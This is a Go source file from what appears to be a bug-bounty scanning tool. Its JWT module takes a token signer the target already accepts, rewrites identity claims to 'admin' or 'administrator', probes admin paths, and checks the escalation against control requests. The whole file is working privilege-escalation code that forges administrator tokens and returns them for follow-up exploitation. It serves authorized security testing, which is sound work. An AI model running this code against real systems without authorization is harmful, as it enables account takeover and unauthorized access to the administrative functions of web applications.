package jwtscan

// Generic JWT identity / privilege escalation.
//
// Once ANY technique in this package has produced a Signer the target
// accepts (alg=none, cracked secret, kid traversal/SQLi, embedded jwk/
// x5c, jku hosting, alg confusion), the real impact is rarely "I can
// mint the SAME token again" -- it is "I can mint a token for someone
// ELSE." This driver takes such a confirmed Signer and tries to reach an
// authorization boundary (an admin area) by rewriting the identity claim
// the token already carries, confirming the escalation with controls
// strict enough that it is never claimed on a page that simply returns
// 200 for everyone.
//
// FALSE-POSITIVE DESIGN -- an escalation is confirmed for a path ONLY
// when every one of these holds, on two independent requests:
//
//   1. The forged admin token gets a 2xx response that differs (status or
//      body length) from BOTH the no-credentials baseline AND the real
//      (ordinary-user) token baseline for that same path.
//   2. POSITIVE control: the identical Signer, signing the token's
//      ORIGINAL claims unchanged, is NOT given that admin response -- it
//      is denied like the ordinary user. This proves the identity claim
//      drove the result, not merely that the Signer is accepted.
//   3. NEGATIVE control: the identical Signer, signing a RANDOM non-admin
//      identity, is also NOT given the admin response. This kills the
//      case where a path returns the same 2xx for any validly-signed
//      token regardless of who it names.
//
// If a path can't satisfy these (e.g. it returns 200 to everyone, or the
// ordinary user can already reach it), nothing is reported for it.

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net/url"
	"strings"

	"bbtool/internal/httpcheck"
)

// DefaultAdminPaths are the authorization boundaries probed when a caller
// supplies none of its own (a real scan passes crawl-discovered paths too).
var DefaultAdminPaths = []string{"/admin", "/admin/", "/administrator", "/admin/dashboard", "/manage", "/management"}

// adminIdentityValues are the identity-claim values tried, most common first.
var adminIdentityValues = []string{"administrator", "admin"}

// EscalationResult reports a confirmed identity escalation and carries the
// forged admin token so a caller can perform the authorized follow-up
// action (bbtool's active-exploitation step), plus enough context to
// reproduce it.
type EscalationResult struct {
	Confirmed     bool
	Technique     string
	AdminURL      string
	IdentityClaim string
	AdminValue    string
	ForgedToken   string
	Carrier       Carrier
	Evidence      string
	RawRequest    string
}

type pathResp struct {
	status int
	length int
	body   string
}

// looksAdminLike reports whether r is a plausible privileged response:
// 2xx, not a block/redirect interstitial, with a non-trivial body.
func looksAdminLike(r pathResp) bool {
	if r.status < 200 || r.status >= 300 {
		return false
	}
	if httpcheck.LooksLikeBlockPage(r.body) || httpcheck.LooksLikeClientRedirect(r.body) {
		return false
	}
	return r.length > 64
}

// differs reports whether two responses are distinguishable by status or
// by more-than-noise body length.
func differs(a, b pathResp) bool {
	return a.status != b.status || !closeEnough(a.length, b.length)
}

func randIdentity() string {
	b := make([]byte, 6)
	_, _ = rand.Read(b)
	return "bbtool-" + hex.EncodeToString(b)
}

// EscalateIdentity tries to escalate token's identity to an admin value
// using signer, against adminPaths under baseURL. Returns the confirmed
// result (Confirmed=false if none) and a reportable Finding (Title=="" if
// nothing confirmed). adminPaths/adminValues may be nil to use the
// defaults.
func EscalateIdentity(ctx context.Context, baseURL, token, source string, signer Signer, adminPaths, adminValues []string) (EscalationResult, Finding) {
	header, claims, _, _, ok := Decode(token)
	if !ok || signer.Sign == nil {
		return EscalationResult{}, Finding{}
	}
	base, err := url.Parse(baseURL)
	if err != nil {
		return EscalationResult{}, Finding{}
	}
	carrier := CarrierFor(Token{Source: source})
	if adminPaths == nil {
		adminPaths = DefaultAdminPaths
	}
	if adminValues == nil {
		adminValues = adminIdentityValues
	}

	// Which identity claims does this token actually carry? Only rewrite
	// ones that exist -- never invent a claim the server doesn't issue.
	var idClaims []string
	for _, name := range identityClaimNames {
		for k := range claims {
			if strings.EqualFold(k, name) {
				idClaims = append(idClaims, k)
			}
		}
	}
	if len(idClaims) == 0 {
		return EscalationResult{}, Finding{}
	}

	get := func(fullURL, tok string) (pathResp, string, bool) {
		if ctx.Err() != nil {
			return pathResp{}, "", false
		}
		s, l, b, raw, err := replayRequest(ctx, fullURL, carrier, tok)
		if err != nil {
			return pathResp{}, "", false
		}
		return pathResp{status: s, length: l, body: b}, raw, true
	}

	forgeWith := func(idClaim, idVal string) (string, bool) {
		c := map[string]any{}
		for k, v := range claims {
			c[k] = v
		}
		c[idClaim] = idVal
		t, err := signer.Sign(header, c)
		return t, err == nil
	}

	for _, p := range adminPaths {
		ref, err := url.Parse(p)
		if err != nil {
			continue
		}
		fullURL := base.ResolveReference(ref).String()

		noAuth, _, ok1 := get(fullURL, "")
		realUser, _, ok2 := get(fullURL, token)
		if !ok1 || !ok2 {
			continue
		}
		// If the ordinary user can already reach an admin-like page here,
		// there's no boundary to cross -- skip (avoids calling a public
		// 200 an "escalation").
		if looksAdminLike(realUser) {
			continue
		}

		// POSITIVE control: signer with ORIGINAL identity must stay denied
		// (look like the ordinary user), else the Signer alone -- not the
		// identity rewrite -- changed the outcome, and this isn't escalation.
		if origTok, ok := forgeWith(idClaims[0], fmt.Sprint(claims[idClaims[0]])); ok {
			ctrl, _, okc := get(fullURL, origTok)
			if !okc || looksAdminLike(ctrl) && differs(ctrl, realUser) {
				continue
			}
		}
		// NEGATIVE control: signer with a RANDOM identity must stay denied.
		if rndTok, ok := forgeWith(idClaims[0], randIdentity()); ok {
			rnd, _, okr := get(fullURL, rndTok)
			if okr && looksAdminLike(rnd) && differs(rnd, noAuth) && differs(rnd, realUser) {
				continue // path grants admin content to any signed token -> not identity-gated
			}
		}

		for _, idClaim := range idClaims {
			for _, idVal := range adminValues {
				adminTok, ok := forgeWith(idClaim, idVal)
				if !ok {
					continue
				}
				resp, raw, okg := get(fullURL, adminTok)
				if !okg || !looksAdminLike(resp) || !differs(resp, noAuth) || !differs(resp, realUser) {
					continue
				}
				// Reproduce on a second, independent request.
				resp2, _, okg2 := get(fullURL, adminTok)
				if !okg2 || !looksAdminLike(resp2) || !differs(resp2, realUser) {
					continue
				}
				res := EscalationResult{
					Confirmed: true, Technique: signer.Name, AdminURL: fullURL,
					IdentityClaim: idClaim, AdminValue: idVal, ForgedToken: adminTok,
					Carrier: carrier,
					Evidence: fmt.Sprintf("Forged %s token with %s=%q (via %s) returned HTTP %d (%d bytes); the ordinary user got HTTP %d and no credentials got HTTP %d.",
						source, idClaim, idVal, signer.Name, resp.status, resp.length, realUser.status, noAuth.status),
					RawRequest: raw,
				}
				return res, Finding{
					Title:     "JWT identity escalation to admin via " + signer.Name,
					Severity:  SeverityHigh,
					Exploited: true,
					Description: fmt.Sprintf("A token from %s was re-forged with the %q claim set to %q using the %s technique, and %s served it a privileged response that neither the real user's token nor an unauthenticated request receives "+
						"(confirmed on two requests, and both a same-signer original-identity control and a random-identity control stayed denied). Anyone can mint an administrator session.",
						source, idClaim, idVal, signer.Name, fullURL),
					Evidence: res.Evidence, URL: fullURL, RawRequest: raw,
				}
			}
		}
	}
	return EscalationResult{}, Finding{}
}
